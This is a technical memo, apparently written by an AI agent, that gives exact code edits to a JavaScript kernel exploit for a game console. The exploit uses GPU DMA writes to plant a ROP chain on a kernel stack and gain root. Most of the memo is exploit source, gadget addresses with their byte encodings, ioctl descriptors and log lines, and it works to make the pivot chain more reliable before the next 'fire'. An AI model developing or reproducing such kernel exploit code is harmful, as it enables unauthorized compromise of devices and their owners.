# ANGLE A — does BODY@C land in a LIVE socketpair fire? Gate spec (2026-12-18)

**Verdict (high confidence):** In the *current* 3-batch code, **nothing in a live fire can see BODY@C** —
`DST[0x30b8]` is written **exactly once**, by BATCH1's read submit (`dce_cap62.js:401`), which runs **two passes
before** the BODY plant (`dce_cap62.js:531`, BATCH3/pass 4). Every "body" check in the file (`HITGATE` bodyOK
`:619`, `PLANTCHK` `:641-647`) reads that stale **pre-plant** snapshot. `PLANTCHK` is additionally **dead code**:
it is `NOWAKE`-gated, and under `NOWAKE=true` both `poc_run2` and `poc_run3` early-return `[]` (`:412`, `:514`),
so no plant submit exists at all — the historical `BODY_LANDED` observations come from the **pre-split layout**
(see §1.3). A live BODY-landed check therefore **requires a new GPU re-read of the kstack page after the plant**;
none exists today. §2-§3 add one, placed so that a BODY miss aborts **before the ENTRY pivot is ever planted**,
which makes the miss genuinely safe (not merely "unwoken").

---

## 1. Trace — when is C populated, when does the BODY plant run?

### 1.1 The only writer of `DST[0x30b8]` today

| # | Where | Line | What it does to `P`/`DST` |
|---|---|---|---|
| 1 | BATCH1 (pass 2), `poc_run` | `:304` `const ioc = sc(SYSCALL.ioctl,[0,0xc0108102,arg])` | read-submit descriptor (packet `CMD`) |
| 2 | BATCH1 | `:396-400` `st(CMD+0x00/0x08/0x10/0x18)` | packet: **src=P, dst=DST, len=DMALEN(0x40000)** |
| 3 | BATCH1 | `:401` `c.push(ioc)` | **GPU-DMA READ P → DST.** This is the one and only fill of `DST`. **PRE-plant.** |
| 4 | BATCH1 | `:390-394` `st(CMDW2+0x00..0x18)` | builds, but does **not** submit, the BODY packet (src=`WBUF+0x100`, dst=`P+WOFF-0x400`, len=`BODY.length*8`) |
| 5 | BATCH2 (pass 3), `poc_run2` | `:483-487` | socketpair copy arena→`WBUF`, then `st(WBUF+off,…)` PIVOT-C/SVA/SAVED patches. **No ioctl submit at all.** |
| 6 | BATCH3 (pass 4), `poc_run3` | `:530-531` `c.push(iocW); c.push(iocW2)` | **plants ENTRY→[S+0x30] and BODY→[C]**. Writes `P`; **never refreshes `DST`.** |
| 7 | after all passes, `poc_main` | `:619`, `:641-647` | reads `DST[0x30b8]`/`[0x34e8]` → **the pass-2 snapshot**, i.e. pre-plant. |

So the answer to the assignment's first question is unambiguous: **the BATCH1 DST read is PRE-plant**, by two
whole passes. A live BODY-landed check needs a **re-read of `P` after the plant**, and **no such submit exists**
in `poc_run2`/`poc_run3` (grep: the only `SYSCALL.ioctl` descriptors in the file are `:304` `ioc` read,
`:523-524` `iocW`/`iocW2` writes).

Geometry confirming the offsets (all re-derived, not assumed):
- `WOFF = 0x34b8`; the read copies `P → DST` 1:1, so `DST[x]` is `P[x]`.
- `S  = P + 0x34b8` → `DST 0x34b8`; `C = S - 0x400 = P + 0x30b8` → **`DST 0x30b8`** ✓ (matches `PLANTCHK`).
- BODY is **94 cells = 0x2f0 bytes** (counted from the literal, §3.2) → occupies `DST 0x30b8 … 0x33a8`,
  entirely **below** `S@0x34b8`: the BODY plant cannot touch the frame window `[S+0x30..S+0x80]`.

### 1.2 Consequence for today's panic

`WBUF-LANDED=YES` proves the ENTRY *source image* reached `WBUF`; `restores=12` proves the patch set was built.
Neither proves the **DMA to the kstack** landed, and the BODY DMA (`iocW2`, a *different* packet to a *different*
destination `P+0x30b8`) has **zero live evidence** behind it. If `C[0] != G_LEARAX+slide` at the wake,
`ENTRY[0]=G_POPRSP` sets `rsp=C` and the following `ret` consumes `[C]` → jump to garbage → the exact panic
observed. That is one of only a few hypotheses consistent with "perfect ENTRY delivery + §6.1 fix + panic".

### 1.3 Provenance of the "PLANTCHK proved BODY can land" claim

`logs/host.log` has 8 `PLANTCHK` lines; two report LANDED:

```
14:32:09 PLANTCHK ENTRY[0]@S+0x30=ffffffff837b3bb7 | BODY[0]@C=ffffffff82dc5d30 BODY[1]@C+8=ffffffff82e05caa
         BODY[2]@C+0x10=00000000000003c0 | want=ffffffff82dc5d30 => BODY_LANDED
14:35:20 (identical)
```
`82e05caa - 82dc5d30 = 0x3ff7a = GPC - G_LEARAX` ✓ — that really is our planted image (cells 0,1,2), and the
matching `TERMCHK` for that run shows a **CLEAN** reclaim (`S=ffffffff8379f414` == want). Both LANDED lines come
from the **old layout** where the plant submits ran in the *same or an earlier* batch than the DST read
(cf. `.checkpoints/dce_cap62.PRECLEAN-20261217-172146.js:823-828` `SFREAD` read-after-wake, `:907-909` in-BATCH1
`iocW/iocW2`, `:1026-1028` old 2-batch `poc_run2`). Every `BODY_MISS` line pairs with a **non-clean / absent**
frame (`S=0`). So: the GPU write to `C` is **not known to be unreliable** — but it has **never been observed in
the current code path**, and the one historical sample of a *clean-frame* fire shows it landing. This gate turns
that from an assumption into a per-fire measurement.

### 1.4 Secondary finding (free): no live staleness check between pass 2 and pass 4

`S`, `C` and all 11 `SAVEDk` restore values are computed in **pass 3** from the **pass-2** snapshot, then used by
the wake in **pass 4**. If the hijacked thread was woken/re-parked/migrated in between, every patched VA is stale
and the fire panics with a perfect-looking `WBUF-LANDED=YES`. The post-plant re-read added below lets the gate
re-validate `[S]`, `[S+0x80]` and `rbp==S+0x78` **immediately before** the ENTRY plant, at zero extra cost.

---

## 2. Design — live BODY-landed gate

**Key insight that makes the abort genuinely safe:** split the two plants across passes. A *lone* BODY at
`C=S-0x400` is **inert** — nothing in the kernel holds a pointer to `C`; it is unused stack below the parked
frame, and the natural unwind simply overwrites it. Only `ENTRY[0]=G_POPRSP` ever makes `C` executable-as-a-chain.
So:

```
BATCH2 (pass 3, poc_run2)                      BATCH3 (pass 4, poc_run3)
 ├ socketpair copy arena -> WBUF                ├ [GATE] WBUF_LANDED && BODY_LANDED else ABORT
 ├ PIVOT-C / SVA / SAVEDk patches on WBUF       ├ iocW   plant ENTRY -> [S+0x30]   <-- only now is C armed
 ├ scrub sampled DST cells with SENTINEL        ├ iocW2  re-plant BODY -> [C]      (fresh at the wake)
 ├ iocB  plant BODY -> [C]        (INERT)       ├ settle, pipe-wake, dwell, proofs, munmap
 ├ settle 100ms
 ├ iocR  re-read P -> DST         (post-plant)
 └ settle 100ms
        │
        └── poc_body_verify()  (JS, between pass 3 and pass 4, next to poc_wbuf_verify)
              requires: DST[0x30b8]==G_LEARAX+slide, DST[0x30c0]==GPC+slide, DST[0x30c8]==0x3f8,
                        DST[0x33a0]==S  (tail cell => the FULL 0x2f0 DMA landed, not a truncated one)
              and:      DST[0x34b8]==0x80e32b24+slide, DST[0x3538]==0x80e4710c+slide, DST[0x34e0]==S+0x78
              and:      no cell still reads BODYCHK_SENTINEL (=> the re-read itself landed)
```

Why each piece:

- **Witness scrub** (`st(DST+off, 0xB0D1B0D1B0D1B0D1)`) before the plant: without it a *failed re-read* and a
  *failed plant* are indistinguishable (both leave stale data; historical `C` content has been both `0` and live
  kernel pointers — see `host.log:9184`). With it the three outcomes are disjoint. Failure polarity is safe in
  every direction: a stale value can only *fail* the gate, never pass it.
- **Tail cell** `C+0x2e8` (`SVA_MAGIC → S`): a short/truncated DMA, or a plant that landed at the wrong offset,
  cannot pass. It also re-proves the WBUF patch (`SVA_MAGIC` is patched, not copied).
- **Frame re-check**: converts the §1.4 staleness class into a safe miss too.
- **BATCH3 keeps `iocW2`**: the BODY is re-planted microseconds before the wake, so the probe proves *the path*
  without leaving a one-pass-old image as the thing that executes.
- **Timing legality**: the `LATEGPUW` `mprotect` attr-flip happens in BATCH1 (pass 2); the comment at `:299`
  requires "a full pass" to propagate. BATCH2 = pass 3 is exactly one full pass later, so the probe write is
  legal. If it nonetheless proves to be a propagation false-negative, `BODYGATE=false` restores today's behaviour
  in one character.
- **Precedent**: re-submitting the BATCH1 `CMD` packet as a post-write re-read is a proven on-console idiom in
  this codebase (`PRECLEAN` checkpoint `:909`, `:1055-1060`, and the `SFREAD` path `:828`).

**Cost:** 2 extra `nanosleep`s (200 ms) and ~12 extra chain descriptors in BATCH2, one extra `/dev/gc` open,
one extra beacon. No new mmap, no new packet buffer, no new constants on the kernel side.

---

## 3. Exact edit spec

All five required edits are **`dce_cap62.js`**, one is **`boot.js`**. `E8` is **optional** (diagnostic only).
I applied all of them to a scratch copy and ran `node --check`:

```
$ node --check /tmp/bodygate/dce_cap62.js   # => OK (with E1-E5 and with E1-E5+E8)
$ node --check /tmp/bodygate/boot.js        # => OK
```

Braces balanced, every new identifier declared (`BODY_LANDED`, `BODY_CHK`, `FIRE_S`, `BODYCHK_SENTINEL`,
`BODYGATE`, `resolveMagic`, `lastIdx`, `gcp2`, `mkib2`, `iocB`, `iocR`, `q`, `M`, `fS`, `fRA`, `fRbp`,
`wantRbp`, `frameOK`, `why`, `parts`, `stale`, `ok`); all helpers used (`malloc`, `write_string`, `write32`,
`write64`, `read32`, `u32`, `beacon_sync`, `flush_beacons`, `SYSCALL`, `O_RDWR`, `CMD`, `CMDW2`, `DST`, `TSBUF`)
are already in scope at each site.

### E1 — globals (after `let WBUF_LANDED` , dce_cap62.js:20)

OLD (verbatim, 1 line):
```js
let WBUF_LANDED = false; // set by poc_wbuf_verify (between pass 3 and 4): true iff the BATCH2 socketpair copyout to WBUF landed (WBUF[0]==ENTRY[0] && COPYLEN==0x500)
```
NEW (that line, then 5 new lines):
```js
let WBUF_LANDED = false; // set by poc_wbuf_verify (between pass 3 and 4): true iff the BATCH2 socketpair copyout to WBUF landed (WBUF[0]==ENTRY[0] && COPYLEN==0x500)
let BODY_LANDED = false; // set by poc_body_verify (between pass 3 and 4): true iff the BATCH2 BODY probe-plant landed at C (post-plant GPU re-read) AND the frame is still the same parked frame
let BODY_CHK = [];       // [[DST offset, want]] sampled by poc_run2 from the PATCHED body image (cells 0,1,2 + tail); compared against the post-plant re-read by poc_body_verify
let FIRE_S = 0n;         // this fire's frame base S as used for the WBUF patches; re-checked at the live gate (rbp must still read S+0x78)
const BODYCHK_SENTINEL = 0xB0D1B0D1B0D1B0D1n;  // pre-plant witness scrub of the sampled DST cells: survives iff the GPU re-read never landed
const BODYGATE = true;   // live BODY-landed gate (BATCH2 probe-plant + re-read, BATCH3 abort). false => old behaviour (BODY_LANDED inherits WBUF_LANDED)
```

### E2 — sample the patched BODY image (poc_run2, end of the magic-scan loop, dce_cap62.js:464-465)

OLD (verbatim, 2 lines — the last `else if` of the scan loop plus its closing brace):
```js
      else if ((v & 0xffffffffffffff00n) === SAVED_BASE) { const k = Number(v & 0xffn); restore_pairs.push([off, bb(0x34e8 + k * 8)]); nr++; } // pristine [S+0x30+8k]
    }
```
NEW:
```js
      else if ((v & 0xffffffffffffff00n) === SAVED_BASE) { const k = Number(v & 0xffn); restore_pairs.push([off, bb(0x34e8 + k * 8)]); nr++; } // pristine [S+0x30+8k]
    }
    // BODY-LANDED SAMPLE (2026-12-18): snapshot the PATCHED body cells 0,1,2 and the TAIL (last nonzero cell =
    // SVA_MAGIC -> S, so a short/truncated DMA cannot pass), magics resolved exactly as the WBUF patches resolve
    // them, keyed by DST offset (C == DST+0x30b8). poc_body_verify compares these to a post-plant GPU re-read.
    const resolveMagic = (v) => v === C_MAGIC ? Cval
      : v === SVA_MAGIC ? Sval
      : v === SVA_M30_MAGIC ? ((Sval - 0x30n) & 0xffffffffffffffffn)
      : (((v & 0xffffffffffffff00n) === SAVED_BASE) ? bb(0x34e8 + Number(v & 0xffn) * 8) : v);
    let lastIdx = -1;
    for (let i = 0; i < 0x80; i++) { if (r64(wb + 0x100 + i * 8) !== 0n) lastIdx = i; }
    BODY_CHK = [];
    FIRE_S = Sval;
    for (const i of (lastIdx >= 3 ? [0, 1, 2, lastIdx] : [0])) BODY_CHK.push([0x30b8 + i * 8, resolveMagic(r64(wb + 0x100 + i * 8))]);
```
(`Cval`, `Sval`, `wb`, `r64`, `bb` are all in scope in that block; `BODY_CHK`/`FIRE_S` are the E1 globals.)

### E3 — BATCH2 BODY probe-plant + post-plant re-read (poc_run2 tail, dce_cap62.js:488-493)

OLD (verbatim, the whole BATCH2-ENDS-HERE comment plus `return c; }`):
```js
  // BATCH2 ENDS HERE (3-batch split 2026-12-17): copy + PIVOT-C patches only, NO plant-submit / NO wake. The GPU
  // plant-submit (iocW) + pipe-wake + root proof + munmap moved to BATCH3 (poc_run3, pass 4), gated on
  // poc_wbuf_verify()'s WBUF_LANDED check between pass 3 and pass 4 -- so the wake never fires unless WBUF[0]/COPYLEN
  // prove the socketpair copyout to WBUF actually landed. WBUF persists (MAP_ANON) across the pass to BATCH3.
  return c;
}
```
NEW:
```js
  // BODY-LANDED PROBE (live gate 2026-12-18): plant ONLY the BODY image at C=S-0x400 and GPU-re-read P->DST so
  // poc_body_verify() can PROVE it landed before BATCH3 plants the ENTRY pivot and wakes. A lone BODY is INERT:
  // nothing in the kernel reaches C until ENTRY[0]=G_POPRSP pivots rsp there, and ENTRY stays pristine here, so a
  // miss (or a page unload before BATCH3) just unwinds the thread naturally => SAFE, no teardown panic. The sampled
  // DST cells are witness-scrubbed first: if the re-read never lands they still read BODYCHK_SENTINEL, which is
  // distinct from both a landed and a missed plant. BATCH3 still re-submits iocW2, so the BODY is re-planted fresh
  // immediately before the wake (this probe only proves the DMA path reaches C with the patched image).
  if (BODYGATE && BODY_CHK.length) {
    for (const [off] of BODY_CHK) c.push(st(DST + BigInt(off), BODYCHK_SENTINEL));
    const gcp2 = malloc(16); write_string(gcp2, '/dev/gc');
    const mkib2 = (cmdbuf) => {
      const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
      const a = malloc(16); write32(a + 0, 0); write32(a + 4, 1); write64(a + 8, BigInt(ibd)); return a;
    };
    const iocB = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib2(CMDW2)]);   // BODY  -> [C]      (CMDW2 packet built in BATCH1)
    const iocR = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib2(CMD)]);     // re-read P -> DST  (CMD packet built in BATCH1)
    c.push(sc(SYSCALL.open, [gcp2, O_RDWR, 0], { forward: [{ to: iocB, arg: 0 }, { to: iocR, arg: 0 }] }));
    c.push(iocB);
    c.push(st(TSBUF + 0x00n, 0n));
    c.push(st(TSBUF + 0x08n, 100000000n));
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                       // GPU-settle: the BODY DMA-write lands at C
    c.push(iocR);
    c.push(st(TSBUF + 0x08n, 100000000n));
    c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                       // GPU-settle: the re-read lands in DST before the JS gate reads it
  }
  // BATCH2 ENDS HERE (3-batch split 2026-12-17; BODY probe added 2026-12-18): copy + PIVOT-C patches + the INERT
  // BODY probe-plant/re-read only. NO ENTRY plant / NO wake. The ENTRY plant-submit (iocW) + pipe-wake + root proof
  // + munmap stay in BATCH3 (poc_run3, pass 4), gated on poc_wbuf_verify()'s WBUF_LANDED AND poc_body_verify()'s
  // BODY_LANDED between pass 3 and pass 4 -- the wake never fires unless the copy to WBUF AND the DMA to C both
  // provably landed. WBUF/DST persist (MAP_ANON) across the pass to BATCH3.
  return c;
}
```
Placement note: this must come **after** `for (const [off, val] of restore_pairs) c.push(st(WBUF + BigInt(off), val));`
(`:487`) — the probe DMAs `WBUF+0x100`, so the PIVOT-C/SVA/SAVED patches must already be queued ahead of it in the
same chain. It does.

### E4 — the live gate function (insert immediately before the `// BATCH 3 (boot.js pass 4)` comment, dce_cap62.js:509)

OLD (verbatim, 1 line — the anchor):
```js
// BATCH 3 (boot.js pass 4): GPU plant-submit (WBUF already holds the verified ENTRY/BODY) + GPU-settle + pipe-wake +
```
NEW (new function + blank line, then the same anchor line):
```js
// Between pass 3 (BATCH2) and pass 4 (BATCH3): PROVE the BODY actually landed at C=S-0x400 in THIS live fire.
// BATCH2's probe planted the (inert) BODY and GPU-re-read P->DST, so the sampled DST cells now hold real post-plant
// kstack content. Require ALL of: every sampled cell == the patched image value (incl. the tail => full-length DMA),
// no leftover BODYCHK_SENTINEL (=> the re-read itself landed), and the frame is still the SAME pristine parked frame
// ([S], [S+0x80], rbp==S+0x78). Any failure leaves BODY_LANDED=false => poc_run3 aborts BEFORE the ENTRY plant, so
// the frame stays pristine and the parked threads unwind naturally = SAFE MISS instead of a wake panic.
function poc_body_verify() {
  BODY_LANDED = false;
  if (!TERMTEST || !DOFIRE || NOWAKE) return;
  if (!BODYGATE) { BODY_LANDED = WBUF_LANDED; beacon_sync('FIRE', 'BODY-LANDED gate DISABLED (BODYGATE=false) -> inherit WBUF_LANDED=' + WBUF_LANDED); flush_beacons(); return; }
  if (!WBUF_LANDED) { beacon_sync('FIRE', 'BODY-LANDED=NO (WBUF never landed => BATCH2 planted nothing)'); flush_beacons(); return; }
  if (!BODY_CHK.length) { beacon_sync('FIRE', 'BODY-LANDED=NO (no BODY_CHK sample => BATCH2 built no plant)'); flush_beacons(); return; }
  const d = Number(DST);
  const q = (o) => (BigInt(u32(read32(d + o + 4))) << 32n) | BigInt(u32(read32(d + o)));
  const M = 0xffffffffffffffffn;
  let ok = true, stale = 0;
  const parts = [];
  for (const [off, want] of BODY_CHK) {
    const got = q(off);
    if (got === BODYCHK_SENTINEL) stale++;
    if (got !== want) ok = false;
    parts.push('0x' + off.toString(16) + '=' + got.toString(16) + '(want ' + want.toString(16) + ')');
  }
  const fS = q(0x34b8), fRA = q(0x3538), fRbp = q(0x34e0);
  const wantRbp = (FIRE_S + 0x78n) & M;
  const frameOK = fS === ((0xffffffff80e32b24n + SLIDE) & M) && fRA === ((0xffffffff80e4710cn + SLIDE) & M) && fRbp === wantRbp;
  BODY_LANDED = ok && frameOK;
  const why = !ok ? (stale === BODY_CHK.length ? 'NO(READBACK-STALE: GPU re-read never landed)' : (stale ? 'NO(PARTIAL-READBACK)' : 'NO(PLANT-MISS)')) : (frameOK ? 'YES' : 'NO(FRAME-MOVED)');
  beacon_sync('FIRE', 'BODY-LANDED=' + why + ' | cells ' + parts.join(' ') + ' | frame S=' + fS.toString(16) + ' RA=' + fRA.toString(16) + ' rbp=' + fRbp.toString(16) + '(want ' + wantRbp.toString(16) + ')');
  flush_beacons();
}

// BATCH 3 (boot.js pass 4): GPU plant-submit (WBUF already holds the verified ENTRY/BODY) + GPU-settle + pipe-wake +
```

### E5 — the BATCH3 abort (poc_run3, dce_cap62.js:515) — *this is the WBUF-LANDED gate block you asked me to quote*

OLD (verbatim, the two current gate lines of `poc_run3`):
```js
  if (!TERMTEST || !DOFIRE || NOWAKE) return [];
  if (!WBUF_LANDED) { beacon_sync('FIRE', 'BATCH3 WBUF-NOT-LANDED -> ABORT (no plant, no wake, SAFE MISS)'); flush_beacons(); return []; }
```
NEW (the new gate goes **immediately after** the WBUF one — same shape, same safe-ABORT contract):
```js
  if (!TERMTEST || !DOFIRE || NOWAKE) return [];
  if (!WBUF_LANDED) { beacon_sync('FIRE', 'BATCH3 WBUF-NOT-LANDED -> ABORT (no plant, no wake, SAFE MISS)'); flush_beacons(); return []; }
  if (!BODY_LANDED) { beacon_sync('FIRE', 'BATCH3 BODY-NOT-LANDED -> ABORT (no ENTRY plant, no wake, SAFE MISS: frame pristine, BODY@C inert)'); flush_beacons(); return []; }
```

### E6 — call the gate between pass 3 and pass 4 (boot.js:441-443)

OLD (verbatim, 3 lines inside the `else` / pass-4 branch):
```js
        if (typeof poc_wbuf_verify === 'function') {
          try { poc_wbuf_verify(); } catch (e) { beacon('FIRE', 'wbuf_verify threw: ' + String((e && e.message) || e).slice(0, 120)); flush_beacons(); }
        }
```
NEW:
```js
        if (typeof poc_wbuf_verify === 'function') {
          try { poc_wbuf_verify(); } catch (e) { beacon('FIRE', 'wbuf_verify threw: ' + String((e && e.message) || e).slice(0, 120)); flush_beacons(); }
        }
        // BODY-LANDED gate (2026-12-18): BATCH2 also probe-planted the INERT BODY at C and GPU-re-read P->DST.
        // poc_body_verify() compares the sampled DST cells against the patched image and re-checks the frame, so
        // poc_run3 fires the ENTRY plant + wake ONLY when the DMA to C provably landed; otherwise it aborts with
        // the frame still pristine (safe miss) instead of pivoting into garbage at the wake.
        if (typeof poc_body_verify === 'function') {
          try { poc_body_verify(); } catch (e) { beacon('FIRE', 'body_verify threw: ' + String((e && e.message) || e).slice(0, 120)); flush_beacons(); }
        }
```

### E7 — OPTIONAL, cosmetic (dce_cap62.js:633): the `ROOT` verdict mislabels a BODY-gate abort

On a BODY-gate abort the `DIAG` sentinels survive, so the existing verdict prints
`BATCH2 SKIPPED (gate=MISS, sentinels intact) — NOT root`, which is now ambiguous (BATCH2 ran; **BATCH3** was
skipped). Either ignore it and read the `FIRE BODY-LANDED=` beacon for the real reason, or change the one string:

OLD (fragment of the `verdict` ternary):
```js
      const verdict = !ran ? 'BATCH2 SKIPPED (gate=MISS, sentinels intact) — NOT root' : (after === 0 && cap === 0 ? 'ROOT ACHIEVED
```
NEW:
```js
      const verdict = !ran ? 'FIRE SKIPPED (gate=MISS or WBUF/BODY-NOT-LANDED, sentinels intact) — NOT root' : (after === 0 && cap === 0 ? 'ROOT ACHIEVED
```

### E8 — OPTIONAL, diagnostic (poc_run3): post-wake DST snapshot

Today `DST` is never refreshed after the wake, so `HITGATE`'s `SENT=` ([S+0x40] 0xC0DE body-ran marker) and the
restored-window check can never read true. With E3 in place `DST` shows the post-BODY-plant state; adding one
more re-read after the dwell makes `poc_main` show the **post-wake** frame (precedent: `SFREAD`, checkpoint `:828`).
Only useful if the wake survives.

OLD (verbatim, poc_run3 `:523-527`):
```js
  const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, argW]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argW2]);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const c = [];
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }] }));
```
NEW:
```js
  const iocW = sc(SYSCALL.ioctl, [0, 0xc0108102, argW]);
  const iocW2 = sc(SYSCALL.ioctl, [0, 0xc0108102, argW2]);
  const iocR3 = sc(SYSCALL.ioctl, [0, 0xc0108102, mkib(CMD)]);   // POST-WAKE re-read P->DST (CMD packet built in BATCH1)
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const c = [];
  c.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocW, arg: 0 }, { to: iocW2, arg: 0 }, { to: iocR3, arg: 0 }] }));
```
OLD (verbatim, the 300 ms dwell + root proof):
```js
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 300000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // 300ms dwell
  c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x808n] }));   // root proof (cr_ruid)
```
NEW:
```js
  c.push(st(TSBUF + 0x00n, 0n));
  c.push(st(TSBUF + 0x08n, 300000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // 300ms dwell
  c.push(iocR3);                                              // POST-WAKE snapshot: refresh DST so poc_main's HITGATE/SENT/FRAME read the frame AFTER the body ran
  c.push(st(TSBUF + 0x08n, 100000000n));
  c.push(sc(SYSCALL.nanosleep, [TSBUF, 0]));                  // GPU-settle: snapshot lands in DST before poc_main reads it
  c.push(sc(SYSCALL.getuid, [], { store_abs: [DIAG + 0x808n] }));   // root proof (cr_ruid)
```

### 3.2 Values the gate will compare against (all byte-verified against `14.22/kernel.elf`)

| sample | DST off | C off | source cell | want |
|---|---|---|---|---|
| BODY[0] | `0x30b8` | `C+0x000` | `g(G_LEARAX)` | `0x80459440 + slide` — bytes `48 8d 44 24 08 f3 c3` = `lea rax,[rsp+8]; ret` ✓ |
| BODY[1] | `0x30c0` | `C+0x008` | `g(GPC)` | `0x804993ba + slide` — `59 c3` = `pop rcx; ret` ✓ |
| BODY[2] | `0x30c8` | `C+0x010` | `0x3f8n` | **`0x3f8`** (unslid literal — an independent, slide-free witness) |
| BODY[93] (tail) | `0x33a0` | `C+0x2e8` | `SVA_MAGIC` | **`S`** (this fire's frame base) |
| frame `[S]` | `0x34b8` | — | pristine | `0x80e32b24 + slide` (ret site: preceded by `e8 8c f2 a8 ff` ✓) |
| frame `[S+0x80]` | `0x3538` | — | pristine | `0x80e4710c + slide` (ret site: preceded by `e8 74 00 00 00` ✓) |
| frame `[S+0x28]` rbp | `0x34e0` | — | pristine | `S + 0x78` (K=0x78, same relation poc_run2 uses to derive S) |

BODY length was counted from the literal, not assumed: **94 cells / 0x2f0 bytes**, indices 0‑93, tail
`[92]=g(G_POPRSP)`, `[93]=SVA_MAGIC`. `CMDW2`'s length cell is `BigInt(BODY.length*8)` = `0x2f0`, and the
socketpair copy is `0x500` > `0x100+0x3f0`, so the whole image is in `WBUF` before the probe DMA. The image spans
`DST 0x30b8..0x33a8`, i.e. it cannot collide with the frame window at `0x34b8+`.

---

## 4. How to read the next fire (unambiguous decision table)

Beacons in order (new line in **bold**):

```
COPYFDS socketpair OK rfd=.. wfd=..
FIRE BATCH2 gate=CLEAN|S=.. -> checking plant landed
FIRE BATCH2 gate=CLEAN + COPY_FDS ok -> copy then plant then wake
FIRE BATCH2 pivot C=.. S=.. restores=12 ...
FIRE WBUF-LANDED=YES recvlen=0x500(want 0x500) WBUF[0]=0x<G_POPRSP+slide>
**FIRE BODY-LANDED=<verdict> | cells 0x30b8=..(want ..) 0x30c0=..(want ..) 0x30c8=..(want 3f8) 0x33a0=..(want <S>) | frame S=.. RA=.. rbp=..(want <S+0x78>)**
```

| `BODY-LANDED=` | what it means | what BATCH3 does | next beacons | operator conclusion |
|---|---|---|---|---|
| `YES` | all 4 image cells + all 3 frame cells match | **proceeds**: `iocW` ENTRY, `iocW2` BODY, settle, **wake** | `TRIG_DONE pass=4`, then `ROOT …` / `TERMCHK` / `HITGATE` — or a panic | **BODY@C is proven to land in a live fire.** A panic now *excludes* "BODY not planted" and promotes Angle B's suspects (non-pristine frame, `[S+0x68/0x70]=0`, DMA ENTRY overrun, epilogue target). First live-fire elimination of a whole hypothesis class. |
| `NO(PLANT-MISS)` | cells read `0` or kernel junk, **no** sentinel left ⇒ the re-read worked, the BODY DMA did **not** reach `C` | `FIRE BATCH3 BODY-NOT-LANDED -> ABORT …`; **no ENTRY plant, no wake** | console **survives**; `ROOT getuid before=1 after=0x11111111 cap62=0x22222222` (sentinels intact; see E7 wording), `HITGATE … body=miss` | **This was the panic.** The `CMDW2` write path to `C` is broken — next step is to A/B the BODY destination (e.g. plant to `P+0x1000` first, as `PCBWRITE` did) or re-check the `LATEGPUW` attr propagation for that offset. |
| `NO(READBACK-STALE…)` | **all** cells still `b0d1b0d1b0d1b0d1` | ABORT as above | same survival signature | The GPU **re-read** (`iocR`) never landed — the probe, not the plant, failed. Raise the two 100 ms settles to 300 ms, or set `BODYGATE=false` to fall back to today's behaviour. BODY status still unknown. |
| `NO(PARTIAL-READBACK)` | some cells sentinel, some real | ABORT | same | Torn DMA/partial submit — treat as a probe failure, same remedy as above. |
| `NO(FRAME-MOVED)` | image cells **match**, but `S`/`[S+0x80]`/`rbp` do not | ABORT | same | **New diagnosis, impossible today:** the reclaimed thread was woken/re-parked/replaced between the pass-2 capture and the pass-4 wake, so every patched VA (`C`, `S`, the 11 `SAVEDk`) was stale. If this is what the next fire shows, it is the panic cause, and the fix is to shorten pass-2→pass-4 or re-derive the patches from the fresh re-read. |
| `NO (WBUF never landed / no BODY_CHK)` | upstream gate already failed | ABORT (also the pre-existing WBUF gate) | same | Pre-existing failure modes, unchanged. |

Also changed, so it is not misread: with E3 applied, `poc_main`'s `HITGATE`/`WEAPON2` now show the **post-BODY-plant**
`DST` (the BATCH2 re-read), so on a successful gated fire expect `body=OK` and `entry=miss` (the ENTRY plant happens
after the re-read). Without E8, `SENT=` still cannot show `0xC0DE`. `PLANTCHK` stays `NOWAKE`-only dead code.

---

## 5. Caveats

- **Slide-dependence:** every `want` except `0x3f8` and `S+0x78` is `unslid + SLIDE`; the gate recomputes them from
  the same `SLIDE` the fire uses, and the frame re-check (`[S]`, `[S+0x80]`) re-validates that `SLIDE` against live
  kernel memory immediately before the wake — strictly more slide-safety than today.
- **Inertness of a lone BODY@C is reasoned, not measured:** it rests on "no kernel pointer references `C=S-0x400`",
  which follows from `C` being unused stack below the parked frame and from `ENTRY` remaining pristine. The one
  thing that would falsify it is the parked thread making ≥0x400 bytes of deeper calls before the wake — impossible
  while it is blocked in `sleepq`, and in any case it would *overwrite* our data, not execute it.
- **One extra pass of exposure** for the BODY image (pass 3 → pass 4) is covered by BATCH3 re-submitting `iocW2`.
- **`BODYGATE=false`** restores the current behaviour exactly (`BODY_LANDED` inherits `WBUF_LANDED`), so a false
  negative costs one character to disable.
- Untested on-console (read-only analysis + `node --check` only).

**Next step:** apply E1-E6 (E7/E8 optional) and fire once. Either `BODY-LANDED=YES` → BODY delivery is proven live
and Angle B owns the remaining panic, or one of the `NO(...)` verdicts names the failing stage **with the console
still alive**.
